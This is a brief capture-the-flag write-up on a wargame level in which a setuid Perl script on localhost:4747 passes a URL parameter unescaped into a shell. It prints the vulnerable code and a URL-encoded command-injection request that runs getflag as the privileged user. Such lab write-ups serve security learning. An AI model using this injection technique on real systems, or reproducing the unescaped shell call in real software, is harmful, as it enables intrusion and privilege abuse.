Similary, the level starts with an executable belonging to the flag04 user and with the setuid bit set.

It is a perl script. In the comments it mentions `localhost:4747`. Using `curl` we can confirm that the port is open, but nothing is `curl`ed.

Adding a URL param to the curl command, we can observe that it is indeed the perl script being executed.

```bash
curl "http://localhost:4747/?x=test"
> test
```

The command being executed by the perl script being:

```perl
sub x {
	$y = $_[0];
	print `echo $y 2>&^1`;
}
```

There is no `"` escaping the y variable, so we can try to inject commands. URL encoding the `;` character, we can execute commands on the server.

```
curl 'localhost:4747?x=%3Bgetflag'
```

This will execute the `getflag` as `flag04` and print the flag in the terminal.
